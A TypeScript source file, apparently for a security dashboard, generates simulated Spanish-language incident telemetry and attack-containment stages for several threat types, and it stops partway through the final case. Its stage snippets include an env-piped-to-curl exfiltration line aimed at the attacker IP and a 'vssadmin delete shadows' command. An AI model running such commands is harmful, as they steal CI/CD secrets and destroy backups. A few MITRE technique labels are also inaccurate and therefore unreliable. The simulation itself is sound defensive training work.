import { EnterpriseIncident } from '../types/incidents';

export interface ThreatArchetypeMetric {
  label: string;
  value: string;
  unit?: string;
  sub: string;
  iconType: 'activity' | 'layers' | 'cpu' | 'lock' | 'shield' | 'network';
}

export interface ThreatSyscallLog {
  timestamp: string;
  syscall: string;
  args: string;
  cgroupStatus: string;
  verdict: 'NOMINAL' | 'STAGE2_DOWNLOAD' | 'EVASION_ATTEMPT' | 'CONTAINED';
}

export interface ThreatStageProgression {
  title: string;
  commandSnippet: string;
  capturedArtifact: string;
  mitreTactic: string;
  analystAssessment: string;
  isCriticalAlert?: boolean;
  alertTitle?: string;
  alertDescription?: string;
  remediationAction?: string;
}

export interface ThreatArchetype {
  id: string;
  badgeLabel: string;
  bannerTitle: string;
  countermeasureName: string;
  countermeasureEnclave: string;
  simulatedEndpoint: string;
  networkLinkText: string;
  chartTitle: string;
  chartSubTitle: string;
  series1Name: string;
  series1Data: number[];
  series1Color: string;
  series2Name: string;
  series2Data: number[];
  series2Color: string;
  metrics: ThreatArchetypeMetric[];
  syscalls: ThreatSyscallLog[];
  stages: {
    stage1: ThreatStageProgression;
    stage2: ThreatStageProgression;
    stage3: ThreatStageProgression;
    stage4: ThreatStageProgression;
  };
}

// Deterministic pseudo-random number generator for realistic telemetry variations per incident
function seededOffset(str: string): number {
  let hash = 0;
  for (let i = 0; i < str.length; i++) {
    hash = (hash << 5) - hash + str.charCodeAt(i);
    hash |= 0;
  }
  return Math.abs(hash);
}

export function getThreatArchetype(incident: EnterpriseIncident): ThreatArchetype {
  const seed = seededOffset(incident.id);
  const incDomain = incident.domainTld.split(' ')[0] || 'corp.internal';

  switch (incident.threatType) {
    case 'PHISHING_CAMPAIGN': {
      const queries = 840 + (seed % 320);
      const blockedTls = (12.4 + (seed % 80) / 10).toFixed(1);
      return {
        id: 'DNS_SINKHOLE',
        badgeLabel: 'DNS SINKHOLE & REVERSE PROXY',
        bannerTitle: 'DNS SINKHOLE WAR ROOM // REVERSE PROXY ENCLAVE',
        countermeasureName: 'Aislamiento DNS Sinkhole & Redirección TLS',
        countermeasureEnclave: `Sinkhole-DNS-01 (10.0.99.53:53 / 10.0.99.53:443)`,
        simulatedEndpoint: `https://${incDomain}:443`,
        networkLinkText: `${incident.sourceIp} <── DNS / TLS ──> 10.0.99.53:53`,
        chartTitle: 'TELEMETRÍA DE RESOLUCIÓN DNS & INTERCEPTACIÓN TLS',
        chartSubTitle: 'Muestreo L7 eBPF Socket Filter (bind/connect)',
        series1Name: 'Consultas DNS / min',
        series1Data: [120, 240, 560, 920, 1140, 480, 80],
        series1Color: '#06b6d4',
        series2Name: 'Redirecciones Sinkhole (%)',
        series2Data: [0, 15, 60, 95, 100, 100, 100],
        series2Color: '#ef4444',
        metrics: [
          {
            label: 'CONSULTAS DNS INTERCEPTADAS',
            value: `${queries}`,
            unit: 'req/min',
            sub: 'Zonas fraudulentas .mx / .com',
            iconType: 'activity',
          },
          {
            label: 'TRÁFICO TLS SINKHOLED',
            value: `${blockedTls}`,
            unit: 'MB/s',
            sub: 'Certificados apócrifos retenidos',
            iconType: 'layers',
          },
          {
            label: 'DOMINIOS EN LISTA NEGRA BGP',
            value: `${24 + (seed % 16)}`,
            unit: 'FQDNs',
            sub: 'Anuncios Null0 en router de borde',
            iconType: 'cpu',
          },
          {
            label: 'ESTADO DE CUARENTENA',
            value: 'SINKHOLE ACTIVO',
            sub: 'Redirección a portal seguro',
            iconType: 'lock',
          },
        ],
        syscalls: [
          {
            timestamp: '00:00:02',
            syscall: 'getaddrinfo(node: "login-bank.mx", ...)',
            args: `query: A IN ${incDomain} -> redirect: 10.0.99.53`,
            cgroupStatus: 'DNS_CACHE: 18MB // SINKHOLE_TRAP',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:08',
            syscall: 'sys_read(fd: 5, tls_client_hello, 1024)',
            args: `SNI: ${incDomain} -> Certificado autofirmado detectado`,
            cgroupStatus: 'TLS_BUFFER: 32MB // CAPTURED',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:15',
            syscall: 'sys_execve("/usr/bin/curl", ["--insecure", ...])',
            args: `Descarga de plantilla clonada de autenticación bancaria`,
            cgroupStatus: 'PROXY_CGROUP: 64MB // TRAPPED',
            verdict: 'STAGE2_DOWNLOAD',
          },
          {
            timestamp: '00:00:22',
            syscall: 'sys_bpf(BPF_PROG_ATTACH, sock_filter_override)',
            args: 'Intento de evasión del filtro eBPF L7 para forzar DNS bypass',
            cgroupStatus: 'ALERT // RESTRICTED_CAP',
            verdict: 'EVASION_ATTEMPT',
          },
          {
            timestamp: '00:00:26',
            syscall: 'netfilter_raw_drop && bgp_route_null0',
            args: 'Inyección de ruta nula BGP y purga de sockets en proxy',
            cgroupStatus: 'QUOTA: 0.0% // QUARANTINE_LOCKED',
            verdict: 'CONTAINED',
          },
        ],
        stages: {
          stage1: {
            title: 'Intercepción de Resolución de Dominio Fraudulento',
            commandSnippet: `getaddrinfo("${incDomain}") -> redirected to sinkhole DNS 10.0.99.53:53`,
            capturedArtifact: `Registro DNS A capturado: ${incident.sourceIp} suplantando ${incident.targetEntity}`,
            mitreTactic: 'T1566.002: Spearphishing Link',
            analystAssessment: `Análisis SecOps: Se ha interceptado una petición de resolución hacia el dominio ${incDomain}. El resolver interno ha aplicado una política de sinkhole DNS redirigiendo las conexiones al proxy de análisis sin alertar a la infraestructura hostil.`,
          },
          stage2: {
            title: 'Captura de Plantilla de Credenciales y Certificado Falso',
            commandSnippet: `TLS 1.3 ClientHello (SNI: ${incDomain}) -> Reverse Proxy TLS MITM Extraction`,
            capturedArtifact: `Certificado SSL apócrifo extraído. SHA-256: ${incident.payloadHashSha256}`,
            mitreTactic: 'T1556: Modify Authentication Process',
            analystAssessment: `Análisis SecOps: El atacante ha transmitido la estructura de cosecha de credenciales a través de un canal seguro. El proxy de cuarentena ha extraído la firma criptográfica y ha catalogado el hash sin exponer a los usuarios legítimos.`,
          },
          stage3: {
            title: 'ANOMALÍA: Intento de Evasión del Sinkhole mediante DNS-over-HTTPS',
            commandSnippet: `POST https://8.8.8.8/dns-query [DoH_Bypass_Attempt] -> eBPF socket intercept`,
            capturedArtifact: `Petición DoH forzada hacia resolver público no autorizado`,
            mitreTactic: 'T1572: Protocol Tunneling',
            analystAssessment: `Alerta SecOps: El malware ha detectado la discrepancia en la resolución local y está intentando una consulta directa vía DoH (DNS-over-HTTPS) para restablecer la comunicación con su centro de mando. Se requiere bloqueo perimetral de egress.`,
            isCriticalAlert: true,
            alertTitle: 'INTENTO DE BYPASS DE SINKHOLE DETECTADO',
            alertDescription: `El vector malicioso intenta omitir la resolución DNS del sandbox mediante túneles DoH cifrados hacia IPs públicas no corporativas.`,
            remediationAction: 'FORZAR DROP DE SOCKET & BLOQUEO BGP NULL0',
          },
          stage4: {
            title: 'Aislamiento Perimetral y Mitigación de Campaña Phishing',
            commandSnippet: `iptables -t raw -I PREROUTING -s ${incident.sourceIp} -j DROP && ip route add blackhole`,
            capturedArtifact: `Campaña neutralizada. FQDNs añadidos a listas globales de bloqueo.`,
            mitreTactic: 'TA0040: Impact Mitigation & Forensic Preservation',
            analystAssessment: `Dictamen SecOps: Amenaza neutralizada. La regla iptables RAW y el descarte BGP han cortado toda comunicación. Los artefactos de phishing y certificados han sido sellados en el registro inmutable DuckDB.`,
          },
        },
      };
    }

    case 'CREDENTIAL_SPRAY': {
      const attempts = 3400 + (seed % 1800);
      return {
        id: 'ITDR_HONEYTOKEN',
        badgeLabel: 'IDENTITY THREAT DEFENSE (ITDR)',
        bannerTitle: 'IDENTITY THREAT DEFENSE // HONEYTOKEN & SSO ENCLAVE',
        countermeasureName: 'Trampa Honeytoken PAM & Cuarentena IAM',
        countermeasureEnclave: `SSO-Canary-Gateway (10.0.99.88:1812 / 10.0.99.88:443)`,
        simulatedEndpoint: `https://sso-auth.${incDomain}/saml2`,
        networkLinkText: `${incident.sourceIp} <── RADIUS/SAML ──> 10.0.99.88:1812`,
        chartTitle: 'VELOCIDAD DE AUTENTICACIÓN FALLIDA (401/403) & BLOQUEOS MFA',
        chartSubTitle: 'Muestreo PAM Audit & Rate Limiting eBPF',
        series1Name: 'Intentos Fallidos / seg',
        series1Data: [45, 120, 380, 890, 1420, 310, 12],
        series1Color: '#f59e0b',
        series2Name: 'Cuentas Honeytoken Bloqueadas',
        series2Data: [0, 4, 18, 52, 94, 94, 94],
        series2Color: '#ef4444',
        metrics: [
          {
            label: 'PETICIONES RADIUS/SAML',
            value: `${attempts}`,
            unit: 'reqs',
            sub: 'Picos de pulverización distribuidos',
            iconType: 'activity',
          },
          {
            label: 'CUENTAS HONEYTOKEN ACTIVAS',
            value: `${12 + (seed % 10)}`,
            unit: 'cebos',
            sub: 'Identidades trampa monitoreadas',
            iconType: 'shield',
          },
          {
            label: 'SESIONES IAM REVOCADAS',
            value: `${28 + (seed % 14)}`,
            unit: 'tokens',
            sub: 'Purga preventiva de refresh tokens',
            iconType: 'cpu',
          },
          {
            label: 'POLÍTICA CONDITIONAL ACCESS',
            value: 'MFA OBLIGATORIO',
            sub: 'Subred origen aislada',
            iconType: 'lock',
          },
        ],
        syscalls: [
          {
            timestamp: '00:00:03',
            syscall: 'pam_authenticate(pamh, "admin_honeytoken_01", ...)',
            args: `IP: ${incident.sourceIp} -> Credenciales de cebo invocadas`,
            cgroupStatus: 'AUTH_AUDIT: 24MB // TRAPPED',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:09',
            syscall: 'sys_sendto(fd: 4, radius_access_reject, 128)',
            args: 'Velocidad de ataque: 140 req/s. Disparo de regla de ratelimit',
            cgroupStatus: 'PAM_DAEMON: 48MB // MONITORED',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:16',
            syscall: 'oauth2_token_introspect(token_id, bearer_hash)',
            args: `Intento de reutilización de token MFA robado`,
            cgroupStatus: 'AUTH_CGROUP: 92MB // CAUGHT',
            verdict: 'STAGE2_DOWNLOAD',
          },
          {
            timestamp: '00:00:21',
            syscall: 'sys_bpf(BPF_MAP_LOOKUP_ELEM, &auth_ratelimit)',
            args: 'Desbordamiento intencionado de tabla de conexiones RADIUS',
            cgroupStatus: 'ALERT // MAP_SATURATION',
            verdict: 'EVASION_ATTEMPT',
          },
          {
            timestamp: '00:00:26',
            syscall: 'cgroup.freeze = 1 && iptables -I INPUT -p udp --dport 1812 -j DROP',
            args: 'Bloqueo estricto del vector en pasarela RADIUS',
            cgroupStatus: 'LOCKED // ZERO_TOLERANCE',
            verdict: 'CONTAINED',
          },
        ],
        stages: {
          stage1: {
            title: 'Sondeo Distribuido de Cuentas y Credenciales',
            commandSnippet: `RADIUS-Access-Request [User-Name: canary_admin] -> ${incident.sourceIp}:${incident.targetedPort}`,
            capturedArtifact: `Diccionario de fuerza bruta detectado: 480 patrones comunes`,
            mitreTactic: 'T1110.003: Password Spraying',
            analystAssessment: `Análisis SecOps: Tráfico de autenticación distribuida detectado contra el servicio SSO. El origen ${incident.sourceIp} ha alcanzado un señuelo honeytoken. La pasarela simula respuestas retardadas para recopilar el diccionario del atacante.`,
          },
          stage2: {
            title: 'Detección de Intentos de Fatiga MFA y Replay de Sesión',
            commandSnippet: `SAML-AuthnRequest -> MFA Push Flood Detection [Rate: 18 push/min]`,
            capturedArtifact: `Hash de sesión capturado: ${incident.payloadHashSha256.substring(0, 24)}...`,
            mitreTactic: 'T1621: Multi-Factor Authentication Request Generation',
            analystAssessment: `Análisis SecOps: El adversario ha intentado un ataque de fatiga MFA tras adivinar una credencial débil. El motor ITDR ha bloqueado las notificaciones salientes a terminales de usuarios y ha aislado el canal en sandbox.`,
          },
          stage3: {
            title: 'ANOMALÍA: Intento de Ataque DoS sobre la Memoria de Sesión PAM',
            commandSnippet: `UDP_FLOOD_RADIUS [1812] -> Desbordamiento de descriptores de sockets PAM`,
            capturedArtifact: `Saturación de cola de autenticación para forzar estado Fail-Open`,
            mitreTactic: 'T1499: Endpoint Denial of Service',
            analystAssessment: `Alerta SecOps: El vector hostil ha intensificado las solicitudes a 2,000 req/s buscando provocar un fallo de memoria y dejar el sistema en modo no restrictivo. Se requiere activación de regla DROP en hardware/XDP.`,
            isCriticalAlert: true,
            alertTitle: 'SATURACIÓN DE SERVICIO DE AUTENTICACIÓN',
            alertDescription: `El atacante está inundando los puertos de autenticación federada intentando forzar un bypass por caída del servicio PAM.`,
            remediationAction: 'ACTIVAR XDP RATE-LIMIT & REVOCAR TOKENS',
          },
          stage4: {
            title: 'Mitigación de Identidad y Cierre de Puertos Expuestos',
            commandSnippet: `${incident.iptablesRule} && revoke_all_user_tokens(${incident.sourceIp})`,
            capturedArtifact: `Identidades protegidas. 0 credenciales corporativas comprometidas.`,
            mitreTactic: 'TA0040: Impact Mitigation & Forensic Preservation',
            analystAssessment: `Dictamen SecOps: Mitigación completada. Regla de descarte inyectada en el firewall de borde, sesiones de usuario revocadas y hashes de ataque archivados para actualización de firmas de acceso condicional.`,
          },
        },
      };
    }

    case 'RANSOMWARE_STAGING': {
      const canaryFiles = 18 + (seed % 12);
      const ioBurst = (38.5 + (seed % 50) / 10).toFixed(1);
      return {
        id: 'STORAGE_CANARY',
        badgeLabel: 'STORAGE CANARY & VOLUME SHIELD',
        bannerTitle: 'RANSOMWARE STORAGE CANARY // RECURSO TRAMPA CIFS/SMB',
        countermeasureName: 'Volumen Señuelo Canary & Congelación I/O',
        countermeasureEnclave: `Canary-SMB-Vault (10.0.99.45:445)`,
        simulatedEndpoint: `smb://10.0.99.45/share_canary_vault`,
        networkLinkText: `${incident.sourceIp} <── SMBv3 / CIFS ──> 10.0.99.45:445`,
        chartTitle: 'VELOCIDAD DE ESCRITURA EN DISCO (IOPS MB/s) & EBPF THROTTLING',
        chartSubTitle: 'Muestreo de eventos I/O en sistema de archivos vfs_write',
        series1Name: 'I/O Escritura (MB/s)',
        series1Data: [2, 8, 25, 78, 110, 18, 0],
        series1Color: '#ec4899',
        series2Name: 'I/O Throttling eBPF (%)',
        series2Data: [0, 5, 20, 80, 100, 100, 100],
        series2Color: '#ef4444',
        metrics: [
          {
            label: 'ARCHIVOS CANARY ACCEDIDOS',
            value: `${canaryFiles}`,
            unit: 'archivos',
            sub: 'Archivos cebo en directorio trampa',
            iconType: 'shield',
          },
          {
            label: 'PICO DE TRANSFERENCIA I/O',
            value: `${ioBurst}`,
            unit: 'MB/s',
            sub: 'Intento de cifrado en bloque masivo',
            iconType: 'layers',
          },
          {
            label: 'SNAPSHOTS INMUTABLES',
            value: '12 / 12 PROTEGIDOS',
            sub: 'Instantáneas ZFS/Btrfs blindadas',
            iconType: 'lock',
          },
          {
            label: 'ESTADO DE PROCESO',
            value: 'I/O PURGADO',
            sub: 'Descriptores cerrados por kernel',
            iconType: 'cpu',
          },
        ],
        syscalls: [
          {
            timestamp: '00:00:02',
            syscall: 'sys_openat(AT_FDCWD, "/mnt/vault/passwords.kdbx.canary", O_RDWR)',
            args: `Acceso no autorizado a archivo cebo por ${incident.sourceIp}`,
            cgroupStatus: 'CANARY_FS: 12MB // TRIPPED',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:08',
            syscall: 'sys_rename("/mnt/vault/finanzas.xlsx", "finanzas.xlsx.locked")',
            args: 'Patrón de renombrado con extensión típica de ransomware',
            cgroupStatus: 'IO_AUDIT: 38MB // DETECTED',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:14',
            syscall: 'sys_write(fd: 8, encrypted_entropy_stream, 65536)',
            args: `Tasa de entropía > 7.92 (Cifrado criptográfico activo)`,
            cgroupStatus: 'THROTTLE: 90% // ACTIVE',
            verdict: 'STAGE2_DOWNLOAD',
          },
          {
            timestamp: '00:00:22',
            syscall: 'vfs_unlink(shadow_copy_path, ...)',
            args: 'Intento de eliminación de instantáneas de recuperación (VSS)',
            cgroupStatus: 'CRITICAL_BLOCK // PRIVILEGED',
            verdict: 'EVASION_ATTEMPT',
          },
          {
            timestamp: '00:00:26',
            syscall: 'cgroup.freeze = 1 && kill -9 <encryptor_pid>',
            args: 'Proceso congelado. Descriptores de archivo revocados',
            cgroupStatus: 'QUOTA: LOCKED // ZERO_DATA_LOSS',
            verdict: 'CONTAINED',
          },
        ],
        stages: {
          stage1: {
            title: 'Intercepción de Acceso a Carpetas Compartidas Cebo',
            commandSnippet: `SMB3_NEGOTIATE_PROTOCOL -> Share: \\\\10.0.99.45\\canary_vault [Read]`,
            capturedArtifact: `Enumeración de recursos compartidos capturada desde ${incident.sourceIp}`,
            mitreTactic: 'T1083: File and Directory Discovery',
            analystAssessment: `Análisis SecOps: Conexión entrante al recurso compartido señuelo Canary-SMB. El atacante está examinando la estructura de archivos en busca de documentos confidenciales. Los archivos señuelo reportan lectura transparente.`,
          },
          stage2: {
            title: 'Detección de Alta Entropía en Escritura (Cifrado de Prueba)',
            commandSnippet: `vfs_write -> Entropy Score: 7.98 / 8.00 [High Entropy Stream]`,
            capturedArtifact: `DLL sideloading y rutina criptográfica interceptada: ${incident.payloadHashSha256.substring(0, 20)}...`,
            mitreTactic: 'T1486: Data Encrypted for Impact',
            analystAssessment: `Análisis SecOps: Se ha detectado una modificación rápida de archivos con entropía extrema, característica inequívoca de un binario cifrador. Los filtros eBPF en el subsistema VFS han ralentizado la velocidad de I/O al 5%.`,
          },
          stage3: {
            title: 'ANOMALÍA: Intento de Destrucción de Copias Ocultas (Shadow Copies)',
            commandSnippet: `vssadmin delete shadows /all /quiet -> Intercepted at kernel layer`,
            capturedArtifact: `Intento de destrucción de puntos de restauración del sistema`,
            mitreTactic: 'T1490: Inhibit System Recovery',
            analystAssessment: `Alerta SecOps: El malware ha intentado invocar rutinas de eliminación de instantáneas de respaldo para imposibilitar la recuperación. El núcleo ha denegado la llamada y bloqueado el identificador de proceso.`,
            isCriticalAlert: true,
            alertTitle: 'INTENTO DE INHIBICIÓN DE RECUPERACIÓN (VSS KILL)',
            alertDescription: `El proceso atacante ha intentado purgar los respaldos del sistema antes de comenzar la extorsión.`,
            remediationAction: 'FORZAR BLOQUEO SMB & CONGELAR PROCESO HOSTIL',
          },
          stage4: {
            title: 'Aislamiento de Red SMB y Bloqueo Definitivo de Host',
            commandSnippet: `${incident.iptablesRule} && sync && zfs snapshot -r pool/data@containment`,
            capturedArtifact: `0 archivos de producción afectados. Binario cifrador preservado.`,
            mitreTactic: 'TA0040: Impact Mitigation & Forensic Preservation',
            analystAssessment: `Dictamen SecOps: Amenaza contenida. Regla iptables DROP aplicada en puerto 445, instantáneas de volumen blindadas y binario archivado para ingeniería inversa y extracción de claves de descifrado.`,
          },
        },
      };
    }

    case 'SUPPLY_CHAIN': {
      return {
        id: 'REGISTRY_QUARANTINE',
        badgeLabel: 'SUPPLY CHAIN REPOSITORY PROXY',
        bannerTitle: 'SUPPLY CHAIN FIREWALL // REGISTRY MIRROR QUARANTINE',
        countermeasureName: 'Proxy de Paquetes & Análisis Heurístico L7',
        countermeasureEnclave: `Registry-Proxy-01 (10.0.99.77:443 / L7 Cilium)`,
        simulatedEndpoint: `https://npm-mirror.${incDomain}/tarballs`,
        networkLinkText: `${incident.sourceIp} <── HTTPS / WebDAV ──> 10.0.99.77:443`,
        chartTitle: 'ANÁLISIS DE INTEGRIDAD DE PAQUETES & RECHAZO DE FIRMAS',
        chartSubTitle: 'Muestreo L7 Cilium Proxy & Verificación SHA-256',
        series1Name: 'Paquetes Inspeccionados',
        series1Data: [15, 34, 85, 140, 210, 65, 8],
        series1Color: '#8b5cf6',
        series2Name: 'Firmas Discrepantes (%)',
        series2Data: [0, 0, 12, 65, 100, 100, 100],
        series2Color: '#ef4444',
        metrics: [
          {
            label: 'PAQUETES VERIFICADOS',
            value: `${480 + (seed % 180)}`,
            unit: 'tarballs',
            sub: 'Inspección de dependencias NPM/PyPI',
            iconType: 'activity',
          },
          {
            label: 'DISCREPANCIA DE HASH',
            value: '1 CRÍTICA',
            sub: `Firma binaria adulterada en ${incDomain}`,
            iconType: 'shield',
          },
          {
            label: 'PIPELINES PROTEGIDOS',
            value: '8 / 8 CI/CD',
            sub: 'Descargas retenidas en buffer',
            iconType: 'layers',
          },
          {
            label: 'ESTADO DE REGISTRO',
            value: 'BLOQUEO L7',
            sub: 'Proxy en cuarentena estricta',
            iconType: 'lock',
          },
        ],
        syscalls: [
          {
            timestamp: '00:00:03',
            syscall: 'http_request("GET /@crypto/secp256k1/-/tarball.tgz")',
            args: `Invocación desde espejo de compilación en ${incident.sourceCountry}`,
            cgroupStatus: 'L7_FILTER: 22MB // INSPECTED',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:09',
            syscall: 'sha256_verify(tarball_buffer, expected_manifest_hash)',
            args: `Discrepancia detectada. Hash recibido: ${incident.payloadHashSha256.substring(0, 16)}...`,
            cgroupStatus: 'SIG_CHECK: FAILED // TRAPPED',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:15',
            syscall: 'tar_extract_sandbox("/tmp/.pkg_extract_dmz")',
            args: 'Detección de script preinstall ofuscado con payloads curl',
            cgroupStatus: 'SANDBOX: 45MB // ISOLATED',
            verdict: 'STAGE2_DOWNLOAD',
          },
          {
            timestamp: '00:00:21',
            syscall: 'sys_connect(remote_c2_socket, ...)',
            args: 'Script preinstall intentando exfiltrar variables ENV de CI/CD',
            cgroupStatus: 'EGRESS: BLOCKED // CILIUM_L7',
            verdict: 'EVASION_ATTEMPT',
          },
          {
            timestamp: '00:00:26',
            syscall: 'cilium_l7_block_registry && iptables -j DROP',
            args: 'Espejo tóxico bloqueado globalmente en clúster K8s',
            cgroupStatus: 'PROTECTED // INTEGRITY_SEALED',
            verdict: 'CONTAINED',
          },
        ],
        stages: {
          stage1: {
            title: 'Interceptación de Descarga de Dependencia Sospechosa',
            commandSnippet: `GET /packages/crypto-core-v2.0.tgz HTTP/1.1 -> Intercepted at Cilium Proxy`,
            capturedArtifact: `Descriptor de paquete recibido desde servidor espejo en ${incident.sourceLocation}`,
            mitreTactic: 'T1195.002: Compromise Software Dependencies',
            analystAssessment: `Análisis SecOps: Solicitud de paquete npm enrutada a través del cortafuegos de dependencias. El archivo tarball procede de un repositorio espejo no verificado en ${incident.sourceLocation} (${incident.sourceCountry}).`,
          },
          stage2: {
            title: 'Verificación de Integridad Criptográfica y Análisis de Script',
            commandSnippet: `sha256sum crypto-core.tgz -> MISMATCH against official registry manifest`,
            capturedArtifact: `Payload oculto en preinstall hook: ${incident.payloadHashSha256}`,
            mitreTactic: 'T1059.004: Unix Shell',
            analystAssessment: `Análisis SecOps: La suma de verificación SHA-256 no coincide con el repositorio upstream oficial. El paquete contiene un script ofuscado programado para ejecutarse durante el ciclo de compilación.`,
          },
          stage3: {
            title: 'ANOMALÍA: Intento de Exfiltración de Variables de Entorno CI/CD',
            commandSnippet: `env | curl -X POST -d @- http://${incident.sourceIp}/collect -> Blocked by Egress Policy`,
            capturedArtifact: `Intento de robo de secretos de repositorio (K8s / AWS / DuckDB)`,
            mitreTactic: 'T1552.001: Credentials in Files',
            analystAssessment: `Alerta SecOps: El script emulado en el entorno de pruebas ha intentado enviar las variables de entorno de compilación hacia la IP externa ${incident.sourceIp}. Las políticas de egress de Cilium han bloqueado el flujo.`,
            isCriticalAlert: true,
            alertTitle: 'INTENTO DE EXFILTRACIÓN DE SECRETOS CI/CD',
            alertDescription: `El paquete contaminado ha intentado transmitir tokens de acceso del entorno de construcción a un servidor C2 no autorizado.`,
            remediationAction: 'AISLAR REGISTRO ESPEJO Y REVOCAR CREDENCIALES',
          },
          stage4: {
            title: 'Bloqueo Global del Registro Tóxico en el Clúster',
            commandSnippet: `${incident.iptablesRule} && cilium networkpolicy create block-toxic-mirror`,
            capturedArtifact: `0 secretos exfiltrados. Paquete neutralizado antes de compilar.`,
            mitreTactic: 'TA0040: Impact Mitigation & Forensic Preservation',
            analystAssessment: `Dictamen SecOps: Vector neutralizado. Política L7 activada para desestimar cualquier consulta futura hacia el espejo de ${incident.sourceCountry}. Evidencia forense indexada en el registro inmutable DuckDB.`,
          },
        },
      };
    }

    case 'FIRMWARE_IMPLANT': {
      return {
        id: 'FIRMWARE_GUARD',
        badgeLabel: 'HARDWARE INTEGRITY & BGP GUARD',
        bannerTitle: 'FIRMWARE INTEGRITY WAR ROOM // HARDWARE TPM MONITOR',
        countermeasureName: 'Aislamiento de Puerto BGP & Attestation TPM',
        countermeasureEnclave: `Hardware-Integrity-Guard (10.0.99.1:179 / SPI-Monitor)`,
        simulatedEndpoint: `bgp://${incident.sourceIp}:179`,
        networkLinkText: `${incident.sourceIp} <── BGP Raw Socket ──> 10.0.99.1:179`,
        chartTitle: 'ANOMALÍAS DE TRAMAS BGP & MONITOREO DE PCR TPM',
        chartSubTitle: 'Muestreo XDP Driver Mode & Verificación Criptográfica SPI',
        series1Name: 'Tramas BGP / seg',
        series1Data: [10, 45, 180, 420, 680, 120, 0],
        series1Color: '#10b981',
        series2Name: 'Tramas Malformadas (%)',
        series2Data: [0, 8, 35, 88, 100, 100, 100],
        series2Color: '#ef4444',
        metrics: [
          {
            label: 'TRAMAS BGP INSPECCIONADAS',
            value: `${1240 + (seed % 400)}`,
            unit: 'paquetes',
            sub: 'Sesión BGP peer peering',
            iconType: 'activity',
          },
          {
            label: 'REGISTRO TPM PCR[0]',
            value: 'DISCORDANTE',
            sub: 'Firma de arranque seguro vulnerada',
            iconType: 'shield',
          },
          {
            label: 'FLASH SPI DE BORDE',
            value: 'BLOQUEO ESCRITURA',
            sub: 'Línea WP activa por hardware',
            iconType: 'lock',
          },
          {
            label: 'ESTADO DE PEERING',
            value: 'SESIÓN TERMINADA',
            sub: 'Regla RAW DROP aplicada',
            iconType: 'cpu',
          },
        ],
        syscalls: [
          {
            timestamp: '00:00:02',
            syscall: 'sys_socket(AF_INET, SOCK_RAW, IPPROTO_TCP)',
            args: `Apertura de socket RAW para trama BGP UPDATE desde ${incident.sourceIp}`,
            cgroupStatus: 'NET_RAW: MONITORED',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:08',
            syscall: 'bgp_parse_nlri(buffer, len: 1420)',
            args: 'Atributo AS_PATH con longitud de desbordamiento de búfer',
            cgroupStatus: 'PARSER_GUARD: TRAPPED',
            verdict: 'NOMINAL',
          },
          {
            timestamp: '00:00:14',
            syscall: 'tpm_pcr_read(pcr_index: 0)',
            args: 'Intento de sobreescritura del módulo DXE en memoria flash',
            cgroupStatus: 'SPI_MEM: PROTECTED',
            verdict: 'STAGE2_DOWNLOAD',
          },
          {
            timestamp: '00:00:22',
            syscall: 'outb(0xCF8, 0x8000F800) [PCI_CONFIG_WRITE]',
            args: 'Intento de manipulación de registros de memoria del chipset de borde',
            cgroupStatus: 'ALERT // HARDWARE_TAMPER',
            verdict: 'EVASION_ATTEMPT',
          },
          {
            timestamp: '00:00:26',
            syscall: 'xdp_hardware_integrity_guard && iptables raw DROP',
            args: 'Corte inmediato en driver de interfaz de red troncal',
            cgroupStatus: 'CONTAINED // HARDWARE_LOCKED',
            verdict: 'CONTAINED',
          },
        ],
        stages: {
          stage1: {
            title: 'Sondeo de Sesión BGP Malformada en Router de Borde',
            commandSnippet: `BGP_OPEN -> Peer ${incident.sourceIp} [Autonomous System: ${incident.asn}]`,
            capturedArtifact: `Cabecera BGP anómala con secuencias de desbordamiento de pila`,
            mitreTactic: 'T1542.001: System Firmware Compromise',
            analystAssessment: `Análisis SecOps: El origen en ${incident.sourceLocation} (${incident.sourceCountry}) ha establecido una sesión de peering BGP inyectando paquetes con atributos malformados diseñados para desbordar la pila del enrutador de borde.`,
          },
          stage2: {
            title: 'Detección de Sobrescritura en Módulo SPI Flash',
            commandSnippet: `SPI_WRITE_PROTECT_TRIGGER -> Tentativa de inyección de binario DXE`,
            capturedArtifact: `Hash del payload firmware interceptado: ${incident.payloadHashSha256}`,
            mitreTactic: 'T1542.001: System Firmware Compromise',
            analystAssessment: `Análisis SecOps: El exploit intenta escribir en la memoria flash de arranque del dispositivo. Los registros de atestación TPM han detectado la tentativa antes de que se altere el estado persistente.`,
          },
          stage3: {
            title: 'ANOMALÍA: Intento de Desactivación de Protección por Hardware',
            commandSnippet: `sys_rawio -> Intento de escritura en puertos de configuración PCI/BIOS`,
            capturedArtifact: `Comando de control hostil buscando anular la protección de arranque`,
            mitreTactic: 'T1499: Firmware Denial of Service',
            analystAssessment: `Alerta SecOps: El atacante intenta forzar una escritura directa en el bus PCI para inutilizar el hardware de arranque. Se requiere aislamiento inmediato del puerto físico mediante eBPF XDP.`,
            isCriticalAlert: true,
            alertTitle: 'INTENTO DE MODIFICACIÓN DE FIRMWARE CRÍTICO',
            alertDescription: `El atacante está intentando alterar permanentemente el chip SPI de arranque del router troncal.`,
            remediationAction: 'ACTIVAR CORTE DE DRIVER XDP & AISLAR PEERING',
          },
          stage4: {
            title: 'Aislamiento del Enlace BGP y Preservación de Firmware',
            commandSnippet: `${incident.iptablesRule} && bgp_neighbor_shutdown(${incident.sourceIp})`,
            capturedArtifact: `Firmware íntegro. Sesión de conmutación aislada y protegida.`,
            mitreTactic: 'TA0040: Impact Mitigation & Forensic Preservation',
            analystAssessment: `Dictamen SecOps: Peering hostil derribado y regla RAW inyectada en la capa de interfaz. Los registros de integridad de la plataforma certifican que no hubo alteración en los chips de almacenamiento.`,
          },
        },
      };
    }

    // Default: ZERO_DAY_EXPLOIT & Generic Advanced Threats (Cowrie Sandbox Enclave)
    default: {
      const packets = 2840 + (seed % 1420);
      const kbs = (74.2 + (seed % 80) / 10).toFixed(1);
      const ramMb = 142 + (seed % 120);

      return {
        id: 'SANDBOX_HONEYPOT',
        badgeLabel: 'HONEYPOT WAR ROOM // DECOY SANDBOX ENCLAVE',
